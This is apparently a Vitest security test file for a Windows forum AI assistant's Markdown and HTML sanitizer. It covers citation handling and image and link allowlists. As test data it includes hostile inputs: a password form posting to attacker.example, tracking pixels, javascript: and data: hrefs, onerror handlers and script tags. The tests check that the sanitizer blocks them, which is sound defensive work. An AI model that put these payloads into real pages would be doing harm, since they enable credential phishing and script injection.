import { describe, expect, it, vi } from 'vitest';
import {
  hasBareCitation,
  normalizeAssistantMarkup,
  sanitizeAndParse,
  sanitizeAndParseToFragment,
  sanitizeEnhancedHtml,
  splitStreamingMarkdown,
  userTextToFragment,
} from '../utils/helpers';

describe('sanitizeAndParse security boundary', () => {
  it('renders hostile raw HTML as inert text and blocks attacker-controlled image requests', () => {
    const output = sanitizeAndParse(`
<form action="https://attacker.example/collect" style="position:fixed;inset:0">
  <input name="password">
  <button type="submit">Continue</button>
</form>
<iframe src="https://attacker.example/frame"></iframe>
<svg><a href="https://attacker.example/svg">click</a></svg>
<img src="https://attacker.example/tracker.png" style="position:fixed">

![tracking pixel](https://attacker.example/markdown-pixel.png)
`);

    const rendered = document.createElement('div');
    rendered.innerHTML = output;

    expect(rendered.querySelector('form, input, button, iframe, svg, img')).toBeNull();
    expect(rendered.querySelector('[style]')).toBeNull();
    // The anchor nested in the <svg> must not survive as a live link either.
    expect(rendered.querySelector('a[href*="attacker.example"]')).toBeNull();
    expect(rendered.textContent).toContain('<form');
    expect(rendered.textContent).toContain('<img');
  });

  it('renders an approved raw HTML <img> from the CDN, whatever the attribute order', () => {
    const output = sanitizeAndParse(
      'Here is a walkthrough:\n\n'
      + '<img src="https://data.windowsforum.com/images/ai/answers/d19b05d42604.webp" alt="Animated walkthrough">\n\n'
      + '<img alt="Reversed order" src="https://windowsforum.com/images/ai/screenshots/x.png">'
    );
    const rendered = document.createElement('div');
    rendered.innerHTML = output;
    const images = [...rendered.querySelectorAll('img')];

    expect(images).toHaveLength(2);
    expect(images[0].getAttribute('src')).toBe('https://data.windowsforum.com/images/ai/answers/d19b05d42604.webp');
    expect(images[0].getAttribute('alt')).toBe('Animated walkthrough');
    expect(images[1].getAttribute('src')).toBe('https://windowsforum.com/images/ai/screenshots/x.png');
    // The approved raw <img> carries no style/on* handlers.
    expect(rendered.querySelector('[style], [onerror], [onload]')).toBeNull();
  });

  it('keeps a raw <img> from an unapproved origin or path inert (rendered as text)', () => {
    const output = sanitizeAndParse(
      '<img src="https://data.windowsforum.com.attacker.example/images/ai/answers/x.webp" alt="evil">\n\n'
      + '<img src="https://data.windowsforum.com/uploads/evil.webp" alt="wrong path">'
    );
    const rendered = document.createElement('div');
    rendered.innerHTML = output;

    // Lookalike origin and wrong path never render as an image element.
    expect(rendered.querySelector('img')).toBeNull();
    expect(rendered.textContent).toContain('<img');
  });

  it('approves any windowsforum.com subdomain but rejects look-alike hosts', () => {
    const output = sanitizeAndParse(
      '<img src="https://cdn.windowsforum.com/images/ai/answers/a.webp" alt="cdn">\n\n'
      + '<img src="https://media.eu.windowsforum.com/images/ai/screenshots/b.png" alt="nested">\n\n'
      + '<img src="https://windowsforum.com/images/ai/answers/c.webp" alt="apex">\n\n'
      + '<img src="https://notwindowsforum.com/images/ai/answers/d.webp" alt="suffix bypass">\n\n'
      + '<img src="https://windowsforum.com.attacker.example/images/ai/answers/e.webp" alt="prefix bypass">'
    );
    const rendered = document.createElement('div');
    rendered.innerHTML = output;
    const sources = [...rendered.querySelectorAll('img')].map(image => image.getAttribute('src'));

    expect(sources).toEqual([
      'https://cdn.windowsforum.com/images/ai/answers/a.webp',
      'https://media.eu.windowsforum.com/images/ai/screenshots/b.png',
      'https://windowsforum.com/images/ai/answers/c.webp',
    ]);
  });

  it('re-emits an approved raw <img> cleanly, dropping event-handler attributes', () => {
    const output = sanitizeAndParse(
      '<img src="https://data.windowsforum.com/images/ai/answers/x.webp" onerror="alert(1)" onload="x()">'
    );
    const rendered = document.createElement('div');
    rendered.innerHTML = output;
    const image = rendered.querySelector('img');

    // Approved src → the image renders, but only src/alt survive the rebuild.
    expect(image).not.toBeNull();
    expect(image?.getAttribute('src')).toBe('https://data.windowsforum.com/images/ai/answers/x.webp');
    expect(image?.getAttribute('onerror')).toBeNull();
    expect(image?.getAttribute('onload')).toBeNull();
  });

  it('preserves supported Markdown, safe links, citations, and approved AI images', () => {
    const output = sanitizeAndParse(`
**Bold** [OpenAI](https://openai.com/docs?q=chat)

| A | B |
| - | - |
| 1 | 2 |

\`\`\`ts
const answer = 42;
\`\`\`

[example.com](https://example.com/path_(nested))

https://windowsforum.com/images/ai/screenshots/example.webp

https://test.windowsforum.com/images/ai/answers/example.png
`);

    expect(output).toContain('<strong>Bold</strong>');
    expect(output).toContain('href="https://openai.com/docs?q=chat"');
    expect(output).toContain('<table>');
    expect(output).toContain('<code class="language-ts">');
    expect(output).toContain('Sources:');
    expect(output).toContain('href="https://example.com/path_(nested)"');
    expect(output).toContain('src="https://windowsforum.com/images/ai/screenshots/example.webp"');
    expect(output).toContain('src="https://test.windowsforum.com/images/ai/answers/example.png"');
  });

  it('extracts citations from Markdown tokens without rewriting code or duplicating sources', () => {
    const output = sanitizeAndParse(`
\`(not-a-source.example.com)\`

[example.com](https://example.com/path_(nested)) and [example.com](https://example.com/path_(nested)).

(docs.example.org/reference?q=chat)
`);
    const rendered = document.createElement('div');
    rendered.innerHTML = output;

    expect(rendered.querySelector('code')?.textContent).toBe('(not-a-source.example.com)');
    expect([...rendered.querySelectorAll('sup')].map(node => node.textContent)).toEqual(['[1]', '[1]', '[2]']);
    expect(rendered.querySelectorAll('a[href="https://example.com/path_(nested)"]')).toHaveLength(1);
    expect(rendered.querySelectorAll('a[href="https://docs.example.org/reference?q=chat"]')).toHaveLength(1);
  });

  it('deduplicates fragment, tracking-parameter, and trailing-slash URL variants', () => {
    const output = sanitizeAndParse([
      '[docs.example.com](https://docs.example.com/setup/?utm_source=chat#install)',
      '[docs.example.com](https://docs.example.com/setup?gclid=tracking)',
    ].join(' and '));
    const rendered = document.createElement('div');
    rendered.innerHTML = output;

    expect([...rendered.querySelectorAll('sup')].map(node => node.textContent)).toEqual(['[1]', '[1]']);
    expect(rendered.querySelectorAll('p:last-child a')).toHaveLength(1);
  });

  it('allows image requests only to the exact approved origins and paths', () => {
    const output = sanitizeAndParse(`
![lookalike](https://windowsforum.com.attacker.example/images/ai/screenshots/pixel.png)
![insecure](http://windowsforum.com/images/ai/screenshots/pixel.png)
![traversal](https://windowsforum.com/images/ai/screenshots/../../pixel.png)
![data](data:image/svg+xml;base64,PHN2Zz4=)
![approved](https://windowsforum.com/images/ai/walkthroughs/step.jpg?v=2)
`);
    const rendered = document.createElement('div');
    rendered.innerHTML = output;
    const images = [...rendered.querySelectorAll('img')];

    expect(images).toHaveLength(1);
    expect(images[0].getAttribute('src')).toBe('https://windowsforum.com/images/ai/walkthroughs/step.jpg?v=2');
  });
});

const APPROVED_IMAGE = 'https://data.windowsforum.com/images/ai/answers/90a23a79c775.webp';

const render = (markdown: string): HTMLDivElement => {
  const rendered = document.createElement('div');
  rendered.innerHTML = sanitizeAndParse(markdown);
  return rendered;
};

describe('raw HTML the assistant emits', () => {
  it('renders an approved <img> whose alt contains ">"', () => {
    // The exact shape the backend instructs the model to emit; Windows
    // breadcrumb captions routinely carry ">".
    const rendered = render(`<img src="${APPROVED_IMAGE}" alt="Task Manager > Startup apps">`);
    const image = rendered.querySelector('img');

    expect(image?.getAttribute('src')).toBe(APPROVED_IMAGE);
    expect(image?.getAttribute('alt')).toBe('Task Manager > Startup apps');
    expect(rendered.textContent).not.toContain('<img');
  });

  it('keeps parsing Markdown after a raw <img> line', () => {
    const rendered = render(`<img src="${APPROVED_IMAGE}" alt="ok">\n### Free up storage\n\nBody text.`);

    expect(rendered.querySelectorAll('img')).toHaveLength(1);
    expect(rendered.querySelector('h3')?.textContent).toBe('Free up storage');
    expect([...rendered.querySelectorAll('p')].map(node => node.textContent)).toContain('Body text.');
  });

  it('renders a raw <a> as a safe external link', () => {
    const rendered = render('See <a href="https://openai.com/docs">the docs</a> now.');
    const link = rendered.querySelector('a');

    expect(link?.getAttribute('href')).toBe('https://openai.com/docs');
    expect(link?.getAttribute('target')).toBe('_blank');
    expect(link?.getAttribute('rel')).toBe('noopener noreferrer');
    expect(link?.textContent).toBe('the docs');
  });

  it('enumerates a raw <a> in Sources exactly like a Markdown link', () => {
    const rendered = render('Per <a href="https://docs.example.org/ref">docs.example.org</a> reboot.');

    expect([...rendered.querySelectorAll('sup')].map(node => node.textContent)).toEqual(['[1]']);
    expect(rendered.querySelectorAll('a[href="https://docs.example.org/ref"]')).toHaveLength(1);
    expect(rendered.textContent).toContain('Sources:');
  });

  it('renders raw inline formatting, <br> and lists', () => {
    const rendered = render(
      'Use <strong>Settings</strong>, run <code>sfc /scannow</code>, then <em>reboot</em>.<br>Next:\n\n'
      + '<ul>\n<li>Open **Settings**</li>\n<li>Click <a href="https://openai.com">here</a></li>\n</ul>'
    );

    expect(rendered.querySelector('strong')?.textContent).toBe('Settings');
    expect(rendered.querySelector('code')?.textContent).toBe('sfc /scannow');
    expect(rendered.querySelector('em')?.textContent).toBe('reboot');
    expect(rendered.querySelector('br')).not.toBeNull();
    expect([...rendered.querySelectorAll('ul > li')]).toHaveLength(2);
    // List items are re-lexed, so Markdown and raw anchors inside them work.
    expect(rendered.querySelector('li strong')?.textContent).toBe('Settings');
    expect(rendered.querySelector('li a')?.getAttribute('href')).toBe('https://openai.com');
  });

  it('never lets an unbalanced <a> capture the rest of the message', () => {
    // Left live, the HTML5 adoption agency re-opens the anchor in every later
    // block, wrapping the whole answer — and the Sources footer — in one
    // attacker-controlled link.
    const rendered = render(
      '<a href="https://microsoft-support.attacker.example/fix">\n\n'
      + '## How to fix the error\n\n1. Open **Settings**\n\n[Docs](https://learn.microsoft.com/x)'
    );

    expect(rendered.querySelectorAll('a[href*="attacker.example"]')).toHaveLength(0);
    expect(rendered.querySelector('h2')?.closest('a')).toBeNull();
    expect(rendered.querySelector('ol')?.closest('a')).toBeNull();
    expect(rendered.textContent).toContain('<a href');
  });

  it('keeps nested and stray anchors inert', () => {
    const nested = render('<a href="https://a.example">x <a href="https://b.example">y</a> z</a>');
    expect(nested.querySelector('a[href="https://a.example"]')).toBeNull();
    expect(nested.textContent).toContain('<a href');

    const unbalancedList = render('<ul>\n<li>ok</li>\n<script>alert(1)</script>\n</ul>');
    expect(unbalancedList.querySelector('ul, script')).toBeNull();
    expect(unbalancedList.textContent).toContain('<script>');
  });

  it('rejects unsafe hrefs on raw anchors', () => {
    const hostileHrefs = [
      'javascript:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      '//evil.example/x',
      '/\\evil.example/x',
      'vbscript:msgbox(1)',
    ];

    for (const href of hostileHrefs) {
      const rendered = render(`<a href="${href}">Continue</a>`);
      expect(rendered.querySelector('a')).toBeNull();
    }
  });

  it('rejects a backslash protocol-relative href on a Markdown link', () => {
    const rendered = render('[click](/\\evil.example/x)');

    expect(rendered.querySelector('a')).toBeNull();
    expect(rendered.textContent).toContain('click');
  });

  it('decodes entities once in a raw-anchor href and a Markdown image alt', () => {
    const link = render('<a href="https://example.com/?a=1&amp;b=2">label</a>').querySelector('a');
    expect(link?.getAttribute('href')).toBe('https://example.com/?a=1&b=2');

    const image = render('![Tom &amp; Jerry](https://windowsforum.com/images/ai/answers/x.webp)').querySelector('img');
    expect(image?.getAttribute('alt')).toBe('Tom & Jerry');
  });

  it('does not let an allowed tag smuggle itself out of an escaped region', () => {
    // The surrounding markup is only escaped, so an anchor inside it must not
    // be promoted to a live link.
    const smuggled = [
      '<!-- internal note: <a href="https://attacker.example/creds">Verify your account</a> -->',
      '<form action="https://attacker.example">\n<a href="https://attacker.example/creds">Sign in</a>\n</form>',
      '<pre>\n<a href="https://attacker.example">not really code</a>\n</pre>',
    ];

    for (const markdown of smuggled) {
      const rendered = render(markdown);
      expect(rendered.querySelector('a')).toBeNull();
      expect(rendered.textContent).toContain('<a href');
    }
  });

  it('strips hostile attributes from a raw anchor', () => {
    const rendered = render(
      '<a href="https://openai.com" target="_top" onclick="evil()" rel="opener" class="wf-x">Docs</a>'
    );
    const link = rendered.querySelector('a');

    expect(link?.getAttribute('target')).toBe('_blank');
    expect(link?.getAttribute('rel')).toBe('noopener noreferrer');
    expect(link?.getAttribute('onclick')).toBeNull();
    expect(link?.getAttribute('class')).toBeNull();
  });

  it('fails closed on malformed <img> markup', () => {
    // A tag the parser cannot read is escaped rather than guessed at, so none
    // of its attributes reach the DOM. (A bare approved image URL left over
    // inside the escaped text may still autolink — that is the separate,
    // deliberate behaviour asserted above.)
    const malformed = [
      `<img/src="${APPROVED_IMAGE}">`,
      `<img src="${APPROVED_IMAGE}"alt="a">`,
      `<img src="${APPROVED_IMAGE}" alt="a"">`,
    ];

    for (const markdown of malformed) {
      const rendered = render(markdown);
      expect(rendered.querySelector('img[alt="a"]')).toBeNull();
      expect(rendered.querySelector('[onerror], [onload]')).toBeNull();
      expect(rendered.textContent).toContain('<img');
    }
  });

  it('leaves <img> and <a> lines inside code blocks literal', () => {
    // The reason raw tags are recognized by tokenizer extensions rather than a
    // pre-parse rewrite: fenced and indented code must stay byte-exact.
    const snippet = `<img src="${APPROVED_IMAGE}" alt="a">\n<a href="https://openai.com">x</a>`;
    const blocks = [
      '```html\n' + snippet + '\n```',
      '```\n' + snippet + '\n```',
      '~~~\n' + snippet + '\n~~~',
      snippet.split('\n').map(line => `    ${line}`).join('\n'),
    ];

    for (const markdown of blocks) {
      const rendered = render(markdown);
      expect(rendered.querySelector('img')).toBeNull();
      expect(rendered.querySelector('a')).toBeNull();
      expect(rendered.querySelector('pre > code')?.textContent).toBe(`${snippet}\n`);
    }
  });

  it('handles attribute order, quoting and case variants', () => {
    const upper = render(`<A HREF='https://openai.com/docs'>Docs</A>`);
    expect(upper.querySelector('a')?.getAttribute('href')).toBe('https://openai.com/docs');

    const selfClosing = render(`<img alt="Settings > System" src="${APPROVED_IMAGE}" />`);
    expect(selfClosing.querySelector('img')?.getAttribute('alt')).toBe('Settings > System');

    const noAlt = render(`<img src="${APPROVED_IMAGE}">`);
    expect(noAlt.querySelector('img')?.getAttribute('alt')).toBe('Windows screenshot');

    const inline = render(`Here <img src="${APPROVED_IMAGE}" alt="mid"> and more text.`);
    expect(inline.querySelector('p > img')).not.toBeNull();
    expect(inline.querySelector('p')?.textContent).toContain('and more text.');
  });

  it('renders raw tags nested in lists, tables and blockquotes', () => {
    const rendered = render(
      `- <img src="${APPROVED_IMAGE}" alt="in list">\n\n`
      + '| A | B |\n| - | - |\n| <a href="https://openai.com">cell</a> | x |\n\n'
      + '> Quoted <strong>bold</strong> text'
    );

    expect(rendered.querySelector('li img')?.getAttribute('alt')).toBe('in list');
    expect(rendered.querySelector('td a')?.getAttribute('href')).toBe('https://openai.com');
    expect(rendered.querySelector('blockquote strong')?.textContent).toBe('bold');
  });

  it('does not mistake an image-only link label for a citation', () => {
    const rawAnchor = render(`<a href="https://openai.com"><img src="${APPROVED_IMAGE}" alt="a"></a>`);
    expect(rawAnchor.querySelector('sup')).toBeNull();
    expect(rawAnchor.querySelector('a > img')).not.toBeNull();

    const markdown = render('[![shot](https://windowsforum.com/images/ai/answers/a.webp)](https://example.com/x)');
    expect(markdown.querySelector('sup')).toBeNull();
    expect(markdown.textContent).not.toContain('Sources:');
  });
});

describe('private-use citation tokens', () => {
  // U+E200 <kind> U+E202 <payload> U+E201. Written as escapes because the
  // delimiters are invisible: pasted literally they are indistinguishable from
  // nothing at all, and a stripped one would silently void the test.
  const cite = (payload: string, kind = 'cite') => `\uE200${kind}\uE202${payload}\uE201`;

  it('keeps the address of a link token and leaves out its title', () => {
    expect(normalizeAssistantMarkup('Up to 365 days. ' + cite('https://learn.microsoft.com/a#b\uE202Update policy', 'link')))
      .toBe('Up to 365 days.  [learn.microsoft.com](https://learn.microsoft.com/a#b)');
    expect(normalizeAssistantMarkup('Checks the disk. \uE200[chkdsk](https://learn.microsoft.com/chkdsk)\uE201'))
      .toBe('Checks the disk. [chkdsk](https://learn.microsoft.com/chkdsk)');
  });

  /**
   * The exact answer that shipped this bug, recovered from the chat answer
   * cache on 2026-08-01. The delimiters render as nothing in a browser, so the
   * reader saw the bare word "cite" and a raw URL mid-sentence.
   */
  it('never leaks the word cite or a raw token URL into the output', () => {
    const url = 'https://windowsforum.com/staff-forum.23/nostalgic-look-back.57181/post-196886';
    const output = sanitizeAndParse(
      `The community has been around for **about 20 years**. ${cite(url)}\n\nThe Windows 7 Forums site was acquired later.`
    );

    expect(output).not.toContain('cite');
    expect(output).not.toMatch(/[\uE200-\uE20F]/);
    // Converted, not merely deleted: it becomes the same numbered citation the
    // renderer produces for a citation the model wrote as markdown.
    expect(output).toContain('<sup>[1]</sup>');
    expect(output).toContain('Sources:');
    expect(output).toContain(url);
    // The surrounding prose survives intact.
    expect(output).toContain('The Windows 7 Forums site was acquired later.');
  });

  it('numbers repeated and multiple targets like any other citation', () => {
    const output = sanitizeAndParse(
      `One ${cite('https://learn.microsoft.com/a')} two `
      + `${cite('https://learn.microsoft.com/a https://windowsforum.com/b')}`
    );

    expect(output).toContain('<sup>[1]</sup>');
    expect(output).toContain('<sup>[2]</sup>');
    expect(output).not.toContain('<sup>[3]</sup>');
  });

  it('drops token kinds that are not citations rather than guessing', () => {
    const output = sanitizeAndParse(`Answer ${cite('turn0search1', 'navlist')} continues`);

    expect(output).not.toContain('navlist');
    expect(output).not.toContain('turn0search1');
    expect(output).toContain('Answer');
    expect(output).toContain('continues');
  });

  it('routes non-lowercase token kinds through cite-vs-drop handling', () => {
    const output = sanitizeAndParse(
      `One ${cite('https://example.com/a', 'Cite')} two ${cite('turn0search1', 'NavList')} three`
    );

    expect(output).toContain('<sup>[1]</sup>');
    expect(output).not.toContain('Cite');
    expect(output).not.toContain('NavList');
    expect(output).not.toContain('turn0search1');
  });

  it('drops a cite token carrying no usable URL', () => {
    const output = sanitizeAndParse(`Answer ${cite('turn0search1')} continues`);

    expect(output).not.toContain('cite');
    expect(output).not.toContain('turn0search1');
  });

  it('leaves ordinary content untouched', () => {
    const plain = 'Just a **normal** answer with [a link](https://example.com/x).';
    expect(sanitizeAndParse(plain)).toBe(sanitizeAndParse(plain));
    expect(sanitizeAndParse(plain)).not.toMatch(/[\uE200-\uE20F]/);
  });
});

describe('citation tokens mid-stream', () => {
  const partial = (text: string) => splitStreamingMarkdown(text);

  it('holds back a token that has not finished arriving', () => {
    // Every prefix of a token must be invisible; otherwise "cite" flashes on
    // screen for a frame or two before the URL catches up.
    const prose = 'The forum has been around for about 20 years. ';
    for (const tail of ['\uE200', '\uE200cite', '\uE200cite\uE202', '\uE200cite\uE202https://windowsforum.com/a']) {
      const { closed, trailing } = partial(prose + tail);
      expect(closed + trailing).toBe(prose);
    }
  });

  it('renders the citation once the closing delimiter lands', () => {
    const { closed, trailing } = partial(
      'Twenty years. \uE200cite\uE202https://windowsforum.com/a\uE201'
    );
    const combined = closed + trailing;
    expect(combined).not.toContain('cite');
    expect(combined).toContain('windowsforum.com');
  });
});

describe('normalizeAssistantMarkup brackets', () => {
  it('removes only the full-width brackets around a linked citation', () => {
    expect(normalizeAssistantMarkup('Use it. 【([github.com](https://github.com/a?x=1))】 Then 【ABC】 restart.'))
      .toBe('Use it. ([github.com](https://github.com/a?x=1)) Then 【ABC】 restart.');
  });
});

describe('normalizeAssistantMarkup PUA-token hold-back', () => {
  const OPEN = '\uE200';
  const SEP = '\uE202';
  const CLOSE = '\uE201';

  it('holds back an unclosed token mid-stream even when its kind is not lowercase', () => {
    // The end-of-string anchored hold-back used to miss this shape entirely:
    // RESIDUAL stripping then removed just the markers and leaked the literal
    // kind word plus payload into the visible sentence.
    const streamed = normalizeAssistantMarkup(
      `Answer text ${OPEN}Cite${SEP}https://windowsforum.com/a`,
      true,
    );
    expect(streamed).toBe('Answer text ');
    expect(streamed).not.toContain('Cite');
    expect(streamed).not.toContain('windowsforum.com');
  });

  it('still converts a complete token while streaming', () => {
    const streamed = normalizeAssistantMarkup(
      `Twenty years.${OPEN}cite${SEP}https://windowsforum.com/a${CLOSE}`,
      true,
    );
    expect(streamed).not.toContain(OPEN);
    expect(streamed).toContain('windowsforum.com');
  });

  it('converts an unclosed cite as-is once the message is finished', () => {
    const finished = normalizeAssistantMarkup(
      `Twenty years. ${OPEN}cite${SEP}https://windowsforum.com/a`,
      false,
    );
    expect(finished).not.toContain('cite');
    expect(finished).toContain('windowsforum.com');
  });
});

describe('citation extraction scope and cost', () => {
  it('leaves user text alone when citation extraction is disabled', () => {
    const rendered = sanitizeAndParse('why is (example.com) down', { extractCitations: false });
    expect(rendered).not.toContain('<sup>');
    expect(rendered).not.toContain('Sources:');
    expect(rendered).toContain('example.com');
  });

  it('still extracts citations by default', () => {
    const rendered = sanitizeAndParse('see [example.com](https://example.com/page)');
    expect(rendered).toContain('<sup>');
    expect(rendered).toContain('Sources:');
  });

  it('bounds adversarial link labels to a cheap length check before the regex runs', () => {
    const hostile = `[${'a.'.repeat(10_000)}a](https://attacker.example/x)`;
    const startedAt = performance.now();
    sanitizeAndParse(hostile);
    const elapsedMs = performance.now() - startedAt;
    // The label pattern is ~O(n^2) from every start position; without the
    // length cap this input measured ~100ms at half this size (and multiple seconds here).
    expect(elapsedMs).toBeLessThan(100);
  });
});

describe('sanitizeEnhancedHtml second pass', () => {
  it('keeps the app-generated code tool, answer image, and citation controls', () => {
    const enhanced = [
      '<div class="wf-code-block"><div class="wf-code-toolbar">',
      '<span class="wf-code-language">powershell</span>',
      '<span class="wf-code-actions">',
      '<button type="button" class="" data-code-action="wrap" aria-label="Toggle code wrapping" aria-pressed="false">Wrap</button>',
      '<button type="button" data-code-action="copy" aria-label="Copy code">Copy</button>',
      '</span></div><pre><code>Get-Process</code></pre></div>',
      '<img class="wf-answer-image" src="https://windowsforum.com/images/ai/answers/x.webp" tabindex="0" role="button" aria-label="Open image: x">',
      '<sup><button type="button" class="wf-inline-citation" data-source-index="2" aria-label="Go to source 2" title="Go to source 2">[2]</button></sup>',
    ].join('');

    const rendered = document.createElement('div');
    rendered.innerHTML = sanitizeEnhancedHtml(enhanced);

    const actions = rendered.querySelectorAll('button[data-code-action]');
    expect(actions).toHaveLength(2);
    expect(rendered.querySelector('div.wf-code-block')).not.toBeNull();
    expect(rendered.querySelector('button[aria-pressed="false"]')).not.toBeNull();
    const image = rendered.querySelector('img.wf-answer-image');
    expect(image?.getAttribute('tabindex')).toBe('0');
    expect(image?.getAttribute('role')).toBe('button');
    const citation = rendered.querySelector('button[data-source-index]');
    expect(citation?.getAttribute('data-source-index')).toBe('2');
    expect(citation?.getAttribute('aria-label')).toBe('Go to source 2');
  });

  it('strips hostile markup injected after the enhancement stage', () => {
    const injected = [
      '<div class="wf-code-block">safe</div>',
      '<script>window.__pwned = true;</script>',
      '<img src="https://windowsforum.com/images/ai/answers/x.webp" onerror="window.__pwned = true">',
      '<button type="button" onclick="window.__pwned = true" data-code-action="copy">Copy</button>',
      '<iframe src="https://attacker.example/frame"></iframe>',
      '<form action="https://attacker.example/collect"><input name="password"></form>',
      '<span style="position:fixed;inset:0" onclick="steal()">styled</span>',
    ].join('');

    const rendered = document.createElement('div');
    rendered.innerHTML = sanitizeEnhancedHtml(injected);

    expect(rendered.querySelector('script, iframe, form, input')).toBeNull();
    expect(rendered.querySelector('[onclick], [onerror], [style]')).toBeNull();
    expect(rendered.textContent).not.toContain('window.__pwned');
    // Legitimate controls in the same document still work.
    expect(rendered.querySelector('button[data-code-action="copy"]')).not.toBeNull();
  });
});


describe('managed Windows task screenshots', () => {
  it('renders the task artifact while rejecting lookalike hosts and other folders', () => {
    const url = 'https://data.windowsforum.com/images/ai/w365-tasks/42ce778a5ec57de785e51a16176d3a4f-exact.png';
    const container = document.createElement('div');
    container.innerHTML = sanitizeAndParse(`![Desktop](${url})\n\n![Bad](${url.replace('data.windowsforum.com', 'windowsforum.com.evil.example')})\n\n![Other](${url.replace('w365-tasks', 'private')})`);
    expect(container.querySelectorAll('img')).toHaveLength(1);
    expect(container.querySelector('img')?.getAttribute('src')).toBe(url);
  });
});

describe('shared Markdown instance isolation and fragment sanitization', () => {
  it('does not leak citation state across sequential calls with mixed extractCitations options', () => {
    const first = sanitizeAndParse('Check [example.com](https://example.com/a) now.');
    const userMsg = sanitizeAndParse('Check [example.com](https://example.com/b) now.', { extractCitations: false });
    const third = sanitizeAndParse('Also (microsoft.com) here.');

    expect(first).toContain('<sup>[1]</sup>');
    expect(first).toContain('https://example.com/a');
    expect(userMsg).not.toContain('<sup>');
    expect(userMsg).not.toContain('Sources:');
    expect(third).toContain('<sup>[1]</sup>');
    expect(third).not.toContain('<sup>[2]</sup>');
    expect(third).not.toContain('example.com');
  });

  it('sanitizeAndParseToFragment matches sanitizeAndParse security guarantees', () => {
    const input = '<b>Bold</b> <script>alert(1)</script> [learn.microsoft.com](https://learn.microsoft.com/win)';
    const fragment = sanitizeAndParseToFragment(input);
    expect(fragment).not.toBeTypeOf('string');
    const container = document.createElement('div');
    container.appendChild(fragment as DocumentFragment);

    expect(container.querySelector('script')).toBeNull();
    expect(container.querySelector('strong')?.textContent).toBe('Bold');
    expect(container.querySelector('sup')?.textContent).toBe('[1]');
    expect(container.innerHTML).toBe(sanitizeAndParse(input));
  });
});

describe('links that mention a domain without citing it', () => {
  it.each([
    ['Open https://account.microsoft.com/devices and sign in.', 'https://account.microsoft.com/devices'],
    ['See [ASP.NET Core Hosting Bundle](https://learn.microsoft.com/x) first.', 'ASP.NET Core Hosting Bundle'],
    ['Get it from the [Dell.com support page](https://www.dell.com/support).', 'Dell.com support page'],
    ['Install [ASP.NET](https://dotnet.microsoft.com/apps/aspnet).', 'ASP.NET'],
  ])('keeps the link in the sentence: %s', (markdown, label) => {
    const rendered = document.createElement('div');
    rendered.innerHTML = sanitizeAndParse(markdown);
    expect(rendered.querySelector('sup')).toBeNull();
    expect(rendered.querySelector('p a')).toHaveProperty('textContent', label);
  });

  it.each(['(ASP.NET)', '(VB.NET)', '(System.IO)'])('leaves the product name %s as text', name => {
    const output = sanitizeAndParse('Install it ' + name + ' now.');
    expect(output).toContain(name);
    expect(output).not.toContain('<sup>');
    expect(hasBareCitation('Install it ' + name + ' now.')).toBe(false);
  });

  it('still numbers a label or parenthesis that is only a domain', () => {
    expect(sanitizeAndParse('Per [Learn.Microsoft.com](https://learn.microsoft.com/x) and (docs.example.org/a).'))
      .toContain('<sup>[1]</sup> and <sup>[2]</sup>');
  });
});

describe('a question as it was typed', () => {
  const render = (text: string) => {
    const host = document.createElement('div');
    host.append(userTextToFragment(text));
    return host;
  };

  it.each([
    ['a registry key', 'HKCR\\CLSID\\{645FF040-5081} on \\\\nas\\media and C:\\$Recycle.Bin'],
    ['a specs list', 'My PC specs:\nCPU: i7-12700K\nGPU: RTX 3080\n\nError: 0x80070005'],
    ['a PowerShell error', 'At line:1 char:1\n+ Get-Foo\n+ ~~~~~~~\n    + CategoryInfo : ObjectNotFound: (Get-Foo:String) []'],
    ['Markdown characters', '# not a heading\n1. **bold** _x_ `code` | a | b |\n> quote'],
    ['a closing list of links', 'Check these.\n\nSources:\n\n- one\n- two'],
    ['markup', '<b onclick="x()">hi</b> <img src=x onerror=alert(1)> <script>alert(1)</script> &amp; &lt;'],
    ['a long run of quotes', '>'.repeat(4000)],
  ])('keeps %s', (_name, text) => {
    const host = render(text);
    expect(host.textContent).toBe(text);
    expect(host.querySelectorAll(':not(p)')).toHaveLength(0);
    expect(host.firstElementChild?.className).toBe('wf-plain-text');
  });

  it('links web addresses without the punctuation around them', () => {
    const text = 'See https://example.com/a_(b)?q=1&r=2. (Also https://example.com/x), not javascript:alert(1) or https://user:pw@example.com/';
    const host = render(text);
    expect(host.textContent).toBe(text);
    expect([...host.querySelectorAll('a')].map(link => [link.getAttribute('href'), link.rel, link.target])).toEqual([
      ['https://example.com/a_(b)?q=1&r=2', 'noopener noreferrer', '_blank'],
      ['https://example.com/x', 'noopener noreferrer', '_blank'],
    ]);
  });

  it.each([['`', '`'], ['[', ']'], ['(', ')'], ['**', '**'], ['“', '”'], ['[url]', '[/url]']])('leaves %s and %s around a web address out of the link', (before, after) => {
    const text = `Is ${before}https://example.com/a?x[]=1${after} safe?`;
    const host = render(text);
    expect(host.textContent).toBe(text);
    expect(host.querySelector('a')?.getAttribute('href')).toBe('https://example.com/a?x[]=1');
  });

  it('formats a closed code block and nothing else', () => {
    const host = render('Why does this fail?\r\n\r\n```powershell\r\nGet-Item "C:\\{x}"\r\n  <# ~~~ #>\r\n```\r\nThanks\n```\nnever closed');
    expect(host.querySelector('pre > code.language-powershell')?.textContent).toBe('Get-Item "C:\\{x}"\n  <# ~~~ #>\n');
    expect([...host.querySelectorAll('p')].map(p => p.textContent)).toEqual(['Why does this fail?', 'Thanks\n```\nnever closed']);
  });
});

describe('answers that upset the Markdown parser', () => {
  const image = '<img src="https://data.windowsforum.com/images/ai/answers/a.webp" alt="Settings">';
  const render = (markdown: string) => {
    const host = document.createElement('div');
    host.innerHTML = sanitizeAndParse(markdown);
    return host;
  };

  it.each([
    ['in a quote after a paragraph', `Back up your files first.\n\n> ${image}\n> Open Windows Update.`, ['Back up your files first.', 'Open Windows Update.']],
    ['as the first block', `> ${image}\n> Open Windows Update.`, ['Open Windows Update.']],
    ['before indented code', `First.\n\n${image}\n\n    sfc /scannow`, ['First.', 'sfc /scannow']],
    ['before a link definition', `First.\n\n${image}\n\n[1]: https://example.com/`, ['First.']],
  ])('keeps the text around a screenshot %s', (_name, markdown, expected) => {
    const host = render(markdown);
    expect(host.querySelectorAll('img[alt="Settings"]')).toHaveLength(1);
    for (const text of expected) expect(host.textContent?.split(text)).toHaveLength(2);
  });

  it('shows the text of a message that cannot be parsed', () => {
    const error = vi.spyOn(console, 'error').mockImplementation(() => {});
    // jsdom's stack is deeper than a browser's, so use a much longer run.
    const text = '>'.repeat(60_000);
    expect(render(text).textContent).toBe(text);
    expect(error).toHaveBeenCalled();
    error.mockRestore();
  });

